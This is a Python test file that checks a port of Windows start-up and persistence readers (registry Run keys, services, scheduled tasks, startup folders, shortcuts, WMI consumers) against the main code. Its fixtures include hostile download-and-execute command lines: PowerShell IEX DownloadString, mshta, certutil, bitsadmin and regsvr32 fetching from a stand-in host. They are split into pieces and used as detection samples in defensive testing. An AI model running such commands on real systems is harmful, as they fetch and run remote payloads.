"""saw-domains' Windows start-up readers answer as main's do, on the same fixture folders and the same
registry, WMI and command line inputs."""
import codecs
import os
from types import SimpleNamespace
from unittest import mock

from stayawake.bots.security.hygiene.autorun import windows
from stayawake.bots.security.hygiene.autorun.surface import AutorunEntry
from tests.support.older_pythons import suffixes_as_python_3_14_splits_them
from tests.support.rust_probe import ProbeCase
from tests.support.samples import joined

ENCODED = joined("powershell.exe -NoP -e", "nc ", "SQBFAFgAIAAoAE4AZQB3AC0ATwBi")
FETCH_RUN = joined("powershell -c \"i", "ex (New-Object Net.WebClient).Download", "String('http://example.test/a')\"")
MSHTA = joined("msh", "ta.exe https://example.test/x.hta")
CERTUTIL = joined("certutil -url", "cache -f https://example.test/a.exe C:\\Users\\Public\\a.exe")
BITS = joined("bitsadmin /trans", "fer job https://example.test/a C:\\x")
COMMANDS = [
    "", "   ", "\"C:\\Program Files\\App\\app.exe\" --start \"a b\"c", "\"C:\\unterminated arg",
    "C:\\Program Files\\App\\app.exe -x 'y z'", "notepad file.txt", "C:\\Tools\\run.BAT \"open", "a  b\tc",
    "C:\\Users\\me\\AppData\\Local\\Temp\\x.ps1 -w hidden", "%APPDATA%\\x.vbs", "wscript.exe //B C:\\x.js",
    "cmd /c \"echo a\"b'c'", "\"\"", "x.exe \"\"", "x.exe a\"b c\"", "\u00e9.exe \u00e9 \u2003 f",
]
TASK_NS = "http://schemas.microsoft.com/windows/2004/02/mit/task"


def task_xml(body, namespace=TASK_NS, declaration=True):
    head = '<?xml version="1.0" encoding="UTF-16"?>\n' if declaration else ""
    xmlns = f' xmlns="{namespace}"' if namespace else ""
    return f"{head}<Task version=\"1.2\"{xmlns}>{body}</Task>"


TASKS = {
    "logon.xml": codecs.BOM_UTF16_LE + task_xml(
        "<Triggers><LogonTrigger/><TimeTrigger/><CalendarTrigger/></Triggers><Settings><Hidden> True </Hidden></Settings>"
        "<Actions><Exec><Command> C:\\Users\\Public\\run.exe </Command><Arguments>-a  b</Arguments></Exec>"
        "<Exec><Command>  </Command></Exec><Exec><Command>c<!-- x -->md.exe</Command><Arguments>/c<x/>tail</Arguments></Exec>"
        "</Actions>").encode("utf-16-le"),
    "plain.xml": task_xml("<Triggers><BootTrigger/><IdleTrigger/></Triggers><Actions><Exec><Command>wscript.exe</Command>"
                          "<Arguments>C:\\x.vbs</Arguments></Exec></Actions>", namespace=None).encode(),
    "other_ns.xml": task_xml("<Triggers><EventTrigger/></Triggers><Actions><Exec><Command>a.exe</Command></Exec></Actions>",
                             namespace="urn:other").encode(),
    "nested/deeper/session.xml": task_xml(
        "<Triggers><SessionStateChangeTrigger/><RegistrationTrigger/></Triggers><Actions>"
        "<Exec><Command><![CDATA[C:\\cdata.exe]]></Command></Exec></Actions>", declaration=False).encode("utf-8-sig"),
    "nested/not_a_task.xml": b"<Other><Exec><Command>x</Command></Exec></Other>",
    "nested/garbage": b"\x00\x01 not xml at all",
    "a_first": b"  <?xml version='1.0'?><Task><Actions><Exec><Command>first.exe</Command></Exec></Actions></Task>",
    "doctype.xml": b"<!DOCTYPE Task [<!ENTITY e \"ent.exe\">]><Task><Actions><Exec><Command>&e;</Command></Exec></Actions></Task>",
    "Upper.xml": b"<Task><Settings><Hidden>false</Hidden></Settings><Actions><Exec><Command>u.exe</Command></Exec></Actions></Task>",
}


def shortcut_bytes(target, *arguments):
    raw = b"L\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 20
    for text in (target, *arguments):
        raw += text.encode("utf-16-le") + b"\x00\x00\x07"
    return raw + b"\x01C:\\ascii\\path.exe\x00%APPDATA%\\y\x00short\x00C:\\ab\x00no-path-here\x00"


class WindowsSurfaceMatchesMain(ProbeCase):
    package = "saw-domains"
    example = "host_autorun_surface_probe"

    def found(self, entries, unread):
        return {"entries": [{"location": e.location, "path": str(e.path), "argv": e.argv, "body": e.body,
                             "shell_lines": e.shell_lines, "argv_is_exact": e.argv_is_exact,
                             "persistence": e.persistence, "script": e.script, "shared": e.shared, "notes": e.notes,
                             "digest": e.digest()} for e in entries],
                "unread": [str(p) for p in unread]}

    def test_registry_places_are_written_as_windows_path_writes_them(self):
        from pathlib import PureWindowsPath
        places = ["HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\x", "HKLM//Software\\\\a\\",
                  "WMI root\\subscription\\c/d", "C:/ProgramData/Microsoft/Windows/Start Menu/Programs/StartUp",
                  "\\\\server\\share\\x\\.\\y", "rel\\..\\z", "", "a\\\u00e9"]
        answers = self.probe([{"ask": "windows_path_text", "text": t} for t in places])
        for place, answer in zip(places, answers):
            with self.subTest(place=place):
                self.assertEqual(answer, str(PureWindowsPath(place)))

    def test_command_lines_split_as_main_splits_them(self):
        answers = self.probe([{"ask": "split_command", "command": c} for c in COMMANDS])
        for command, answer in zip(COMMANDS, answers):
            with self.subTest(command=command):
                self.assertEqual(answer, windows.split_command(command))

    def write_tasks(self):
        root = self.work / "Tasks"
        for name, raw in TASKS.items():
            (root / name).parent.mkdir(parents=True, exist_ok=True)
            (root / name).write_bytes(raw)
        (root / "zz_dir_link").symlink_to(root / "nested", target_is_directory=True)
        (root / "dangling").symlink_to(root / "missing")
        return root

    def test_task_definitions_read_as_main_reads_them(self):
        root = self.write_tasks()
        paths = sorted(p for p in root.rglob("*") if p.is_file())
        answers = self.probe([{"ask": "parse_task", "path": str(p)} for p in paths])
        for path, answer in zip(paths, answers):
            with self.subTest(task=path.name):
                expected = windows.parse_task(path.read_bytes())
                self.assertEqual(answer, None if expected is None else [[list(a) for a in expected[0]], *expected[1:]])

    def test_task_folders_give_the_entries_main_gives(self):
        root = self.write_tasks()
        folders = [str(root), str(self.work / "absent"), None]
        answers = self.probe([{"ask": "task_entries", "folder": f} for f in folders])
        for folder, answer in zip(folders, answers):
            with self.subTest(folder=folder):
                unread = []
                entries = windows.task_entries(None if folder is None else root.__class__(folder), unread, AutorunEntry)
                self.assertEqual(answer, self.found(entries, unread))

    def test_startup_folders_give_the_entries_main_gives(self):
        folder = self.work / "Startup"
        folder.mkdir()
        (folder / "run.bat").write_bytes(b"@echo off\r\nstart C:\\x.exe\r\n")
        (folder / "wide.cmd").write_bytes(codecs.BOM_UTF16_LE + "echo wide".encode("utf-16-le"))
        (folder / "Desktop.INI").write_text("[.ShellClassInfo]")
        (folder / "app.lnk").write_bytes(shortcut_bytes("C:\\Users\\me\\AppData\\Local\\Temp\\a.exe", "--go", "now"))
        (folder / "Second.LNK").write_bytes(shortcut_bytes("nothing runnable", "arg"))
        (folder / ".lnk").write_bytes(shortcut_bytes("C:\\hidden.exe"))
        (folder / "..lnk").write_bytes(b"dots")
        (folder / "sub").mkdir()
        (folder / "broken").symlink_to(folder / "missing")
        (folder / "linked.bat").symlink_to(folder / "run.bat")
        locked = folder / "locked.vbs"
        locked.write_text("x")
        locked.chmod(0)
        self.addCleanup(locked.chmod, 0o600)
        not_a_folder = self.work / "file"
        not_a_folder.write_text("x")
        folders = [str(folder), str(self.work / "absent"), str(not_a_folder)]
        [answer] = self.probe([{"ask": "startup_entries", "folders": folders}])
        unread = []
        with suffixes_as_python_3_14_splits_them():
            entries = windows.startup_entries([folder, self.work / "absent", not_a_folder], unread, AutorunEntry)
        self.assertEqual(answer, self.found(entries, unread))

    def registry(self):
        run = r"Software\Microsoft\Windows\CurrentVersion\Run"
        services = r"SYSTEM\CurrentControlSet\Services"
        values = {
            f"HKCU|{run}|False": [["zeta", "C:\\z.exe -q"], ["alpha", ENCODED], ["blank", "  "], ["multi", ["a", "b"]],
                                  ["number", 5], ["", "C:\\default.exe"]],
            f"HKLM|{run}|True": [["wow", "\"C:\\Program Files (x86)\\w.exe\" /min"]],
            f"HKLM|{run}Once|False": None,
            f"HKLM|{services}\\svc": [["ImagePath", "C:\\Users\\Public\\svc.exe -k"], ["Start", 2], ["Type", 16]],
            f"HKLM|{services}\\manual": [["ImagePath", "C:\\m.exe"], ["Start", 3], ["Type", 16]],
            f"HKLM|{services}\\driver": [["ImagePath", "C:\\d.sys"], ["Start", 2], ["Type", 1]],
            f"HKLM|{services}\\twice": [["Start", 3], ["ImagePath", "C:\\t.exe"], ["Start", 2], ["Type", 0x60]],
            f"HKLM|{services}\\textstart": [["ImagePath", "C:\\s.exe"], ["Start", "2"], ["Type", 16]],
            f"HKLM|{services}\\locked": None,
        }
        subkeys = {f"HKLM|{services}": ["twice", "svc", "manual", "driver", "textstart", "locked", "gone"]}
        return {"values": values, "subkeys": subkeys}

    def main_registry(self, given):
        def values(hive, key, wow64=False):
            held = given["values"].get(f"{hive}|{key}|{wow64}", [])
            return None if held is None else [tuple(pair) for pair in held]

        def subkeys(hive, key):
            held = given["subkeys"].get(f"{hive}|{key}", [])
            return None if held is None else list(held)
        return SimpleNamespace(values=values, subkeys=subkeys)

    def test_registry_keys_give_the_entries_main_gives(self):
        given = self.registry()
        unreadable = {"values": {}, "subkeys": {r"HKLM|SYSTEM\CurrentControlSet\Services": None}}
        cases = [("run_key_entries", given), ("service_entries", given), ("service_entries", unreadable)]
        answers = self.probe([{"ask": ask, "registry": registry} for ask, registry in cases])
        for (ask, registry), answer in zip(cases, answers):
            with self.subTest(ask=ask):
                unread = []
                entries = getattr(windows, ask)(self.main_registry(registry), unread, AutorunEntry)
                self.assertEqual(answer, self.found(entries, unread))

    def test_wmi_consumers_give_the_entries_main_gives(self):
        cases = [
            {"returncode": 0, "stdout": '[{"kind":"command","name":"b","command":"C:\\\\x.exe /q","executable":null},'
                                        '{"kind":"script","name":"a","command":null,"script":"' + FETCH_RUN.replace('"', '\\"') + '"},'
                                        '{"kind":"command","name":7,"command":"","executable":"C:\\\\e.exe"}, 3, null]'},
            {"returncode": 0, "stdout": '{"kind":"script","name":"one","command":"s.vbs","script":"  "}'},
            {"returncode": 0, "stdout": ""},
            {"returncode": 0, "stdout": "not json"},
            {"returncode": 1, "stdout": "[]"},
            {"returncode": None, "stdout": ""},
        ]
        answers = self.probe([{"ask": "wmi_entries", **case} for case in cases])
        for case, answer in zip(cases, answers):
            with self.subTest(case=case):
                done = None if case["returncode"] is None else SimpleNamespace(**case)
                unread = []
                entries = windows.wmi_entries(lambda argv, done=done: done, unread, AutorunEntry)
                self.assertEqual(answer, self.found(entries, unread))

    def test_command_shapes_match_main(self):
        env = {"HOME": str(self.work), "TEMP": "C:\\Users\\me\\AppData\\Local\\Temp", "PUBLIC": "C:\\Users\\Public"}
        lines = [ENCODED, FETCH_RUN, MSHTA, CERTUTIL, BITS, joined("rundll32.exe javas", "cript:alert(1)"),
                 joined("regsvr32 /s /n /u /i:https://example.test/f.sct scr", "obj.dll"),
                 "wscript.exe %TEMP%\\x.vbs", "\"C:\\Users\\Public\\run.exe\" -go", "C:\\Program Files\\ok.exe",
                 "python3.11 C:\\Users\\me\\Downloads\\x.py", "node.exe 'C:\\Users\\Public\\x.js'"]
        cases = [{"location": "windows-run-key", "path": "HKCU\\Run\\x", "argv": windows.split_command(line),
                  "body": f"x = {line}", "shell_lines": [line], "script": ""} for line in lines]
        cases += [{"location": "windows-wmi-consumer", "path": "WMI\\x", "argv": [], "body": "", "shell_lines": [],
                   "script": "Run()"},
                  {"location": "launch-agent", "path": "/x", "argv": ["sh", "-c", ENCODED], "body": ENCODED,
                   "shell_lines": [], "script": ""}]
        answers = self.probe([{"ask": "command_shapes", "entry": case, "env": env} for case in cases])
        for case, answer in zip(cases, answers):
            with self.subTest(case=case["argv"]):
                entry = AutorunEntry(location=case["location"], path=case["path"], argv=case["argv"], body=case["body"],
                                     shell_lines=case["shell_lines"], script=case["script"])
                with mock.patch.dict(os.environ, env, clear=True):
                    self.assertEqual(answer, windows.command_shapes(entry))
